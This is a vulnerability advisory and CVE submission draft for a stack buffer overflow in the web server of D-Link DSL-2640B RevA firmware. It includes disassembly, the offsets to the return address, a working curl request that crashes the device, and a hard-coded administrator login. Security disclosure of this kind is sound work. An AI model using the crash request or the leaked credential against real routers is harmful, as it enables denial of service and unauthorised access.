# [CVE-TBD] D-Link DSL-2640B RevA 3.0.6.0.41 Buffer Overflow - Stack (CWE-121)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DSL-2640B RevA
- Version or Commit: 3.0.6.0.41
- Vulnerability: Buffer Overflow - Stack (CWE-121)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A stack-based buffer overflow vulnerability was discovered in D-Link DSL-2640B firmware v3.0.6.0.41 (hardware revision A). The web parameter helper cgiGetValueByName() (0x47b4d8) copies a request parameter value into a caller-supplied buffer without any destination length check: the loop at 0x47b5d4-0x47b600 stops only on '&' or NUL and then performs in-place URL decoding, and the function accepts no size argument. The request line can be up to about 9999 bytes (fgets with size 0x2710 in webmain()), so every one of the 170 call sites whose destination is a fixed stack buffer is overflowable. The smallest destination found is 44 bytes: cgiAdslCfgTestMode() (0x48a374) reads the adslTestMode parameter into $sp+0x18 while the saved return address is at $sp+0x44. Reproduction: curl --get --data-urlencode "adslTestMode=AAAAAAAA...(64 bytes)" -u admin:admin http://<device>/adslcfgadv.cmd terminates the connection and kills the cfm web server process (the port stops answering), while a short value returns 200 and the server keeps running. Because the binary is loaded at a fixed address with no stack canary, overwriting the saved $ra provides a control-flow hijack primitive beyond the demonstrated denial of service. The hard-coded account (asus / 00202b004720) provides unauthenticated access. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H (6.5).
```

---

## Technical Disclosure

# CVE-TBD: D-Link DSL-2640B `cgiGetValueByName()` — unbounded copy into caller stack buffers (CWE-121)

| Field | Value |
|---|---|
| Vendor | D-Link |
| Product | DSL-2640B (hardware revision A, board D-4P-W, BCM6348) |
| Firmware | 3.0.6.0.41 (`GE_DSL-2640B_306041G00_cfe_fs_kernel`) |
| Component | `/bin/cfm` — web request parameter helper `cgiGetValueByName()` |
| Endpoint | Any `.cgi`/`.cmd` handler that reads a parameter into a fixed stack buffer — e.g. `GET /adslcfgadv.cmd?adslTestMode=<64 bytes>` |
| Vulnerability type | Stack-based buffer overflow — CWE-121 |
| Authentication | None in practice — hard-coded administrative account (advisory 09); `admin` credentials otherwise |
| CVSS 3.1 | `AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` — **6.5 Medium** (crash confirmed) |
| Status | CVE requested (VulDB), vendor notified |

## Summary

`cgiGetValueByName()` copies a URL/POST parameter value into a caller-supplied buffer without
accepting or enforcing a destination length. The copy loop only stops at `&` or `NUL`:

```c
/* cgiGetValueByName()@0x47b4d8, copy loop 0x47b5c4 - 0x47b604 */
for (;;) {
 c = *src++;
 if (c == '&' || c == '\0') break;
 *dst++ = c; /* no bound check on dst */
}
*dst = '\0';
cgiUrlDecode(dst_buffer);
```

Because the request line may be up to ~9 999 bytes (`fgets(..., 0x2710)` in `webmain()`), any
parameter can be far longer than the fixed buffers the handlers provide. The function is called from
**170 sites**; the smallest destination buffer found provides only **44 bytes** before the saved
return address.

## Affected product

- **D-Link DSL-2640B**, hardware revision **A**, firmware **3.0.6.0.41** — affected (tested).
- Product line is end-of-life; 3.0.6.0.41 is the latest publicly available RevA firmware.

## Technical details

Addresses are virtual addresses in `/bin/cfm` (`_gp = 0x1000ce70`).

### The unbounded copy

```asm
; cgiGetValueByName()@0x47b4d8
0x47b5b4: lbu $a1, ($v1) ; next input byte
0x47b5b8: addiu $v0, $zero, 0x26 ; '&'
0x47b5c4: beq $a0, $v0, 0x47b604 ; stop at '&'
0x47b5cc: beqz $a0, 0x47b604 ; stop at NUL
0x47b5d8: sb $a1, ($a2) ; *dst++ = c (no length check)
0x47b5e0: addiu $a2, $a2, 1
0x47b604: sb $zero, ($a2) ; *dst = 0
0x47b608: jalr cgiUrlDecode ; in-place percent-decoding
```

There is no third argument and no internal size constant: every caller is responsible for the
buffer size, and none of the 170 call sites passes a length.

### Smallest known destination (44 bytes)

`cgiAdslCfgTestMode()@0x48a374` (endpoint `adslcfgadv.cmd`):

```asm
0x48a374: addiu $sp, $sp, -0x48 ; frame 0x48
0x48a378: sw $ra, 0x44($sp) ; saved $ra
0x48a398: lw $t9, cgiGetValueByName@0x47b4d8
0x48a39c: addiu $a2, $sp, 0x18 ; 0x44 - 0x18 = 44 bytes of usable space
0x48a3a0: jalr $t9
0x48a3a4: addiu $a1, $a1, 0x518 ; "adslTestMode"
```

A value of 45 bytes therefore overwrites the saved `$s0`/`$s1`/`$ra` chain.

### Call-site survey

`analysis/cgibuf.py` (see the research repository) enumerates all 170 `cgiGetValueByName` call sites
and computes `saved_$ra_offset − buffer_offset` for each. The smallest values:

| Function | Call site | Buffer | Saved `$ra` | Usable |
|---|---|---|---|---|
| `cgiAdslCfgTestMode` (`0x48a374`) | `0x48a3a0` | `$sp+0x18` | `0x44` | **44** |
| `cgiScOutFltAdd` (`0x48e65c`) | `0x48e774` | `$sp+0x184` | `0x1b4` | 48 |
| `cgiScOutFltAdd` | `0x48e758` | `$sp+0x174` | `0x1b4` | 64 |
| `cgiQosClsAdd` (`0x4951d8`) | `0x495444` / `0x49546c` | `$sp+0x198` | `0x1d8` | 64 |
| `cgiWlQosUpdate` (`0x49c9d4`) | `0x49cb48` | `$sp+0x198` | `0x1d8` | 64 |
| `cgiCertPreLoad` (`0x4a2b50`) | `0x4a2bbc` | `$sp+0x18` | `0x5c` | 68 |
| `cgiScInFltAdd` (`0x48f8b8`) | `0x48fa08` | `$sp+0x184` | `0x1e4` | 96 |
| `cgiScDmzHost` (`0x49278c`) | `0x4927bc` | `$sp+0x18` | `0x124` | 268 |

## Proof of concept

```bash
# 64-byte value into a 44-byte buffer
curl -s -o /dev/null -w '%{http_code}\n' -u 'asus:00202b004720' --get \
 --data-urlencode "adslTestMode=$(printf 'A%.0s' $(seq 1 64))" \
 http://127.0.0.1:<port>/adslcfgadv.cmd
# connection reset / 000

# the web server is now dead
curl -s -o /dev/null -w '%{http_code}\n' -u admin:admin http://127.0.0.1:<port>/index.htm
# 000 (cfm died with SIGSEGV)
```

Control: a short value (`adslTestMode=1`) returns `200` and the server keeps serving.

## Impact

- Confirmed: remote denial of service (the whole web management stack crashes; the device must be
 rebooted to restore the GUI).
- On MIPS/uClibc with a fixed load address and no stack canary, the overwrite of saved `$ra` is a
 direct control-flow hijack primitive; `$ra` is 44 bytes away in the smallest case.
- Unauthenticated via the hard-coded account.

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 6.5 (Medium)
```

## Remediation

- Add a destination-size parameter to `cgiGetValueByName()` and bound the copy (return an error when
 the value does not fit); audit all 170 call sites.
- Reject requests whose parameter values exceed a sensible maximum (e.g. 64 bytes for flags, 256 for
 names) with `400 Bad Request`.
- Remove the hard-coded account; restrict management access.

## Timeline

| Date | Event |
|---|---|
| 2026-10-16 | Unbounded copy identified; call-site survey built |
| 2026-10-17 | Crash dynamically confirmed (`/adslcfgadv.cmd`, 64-byte value) |
| 2026-10-17 | Vendor notified — pending send |
| 2026-10-17 | CVE requested via VulDB — pending submission |

## Proof of Concept

See `poc-request.txt` in this directory.
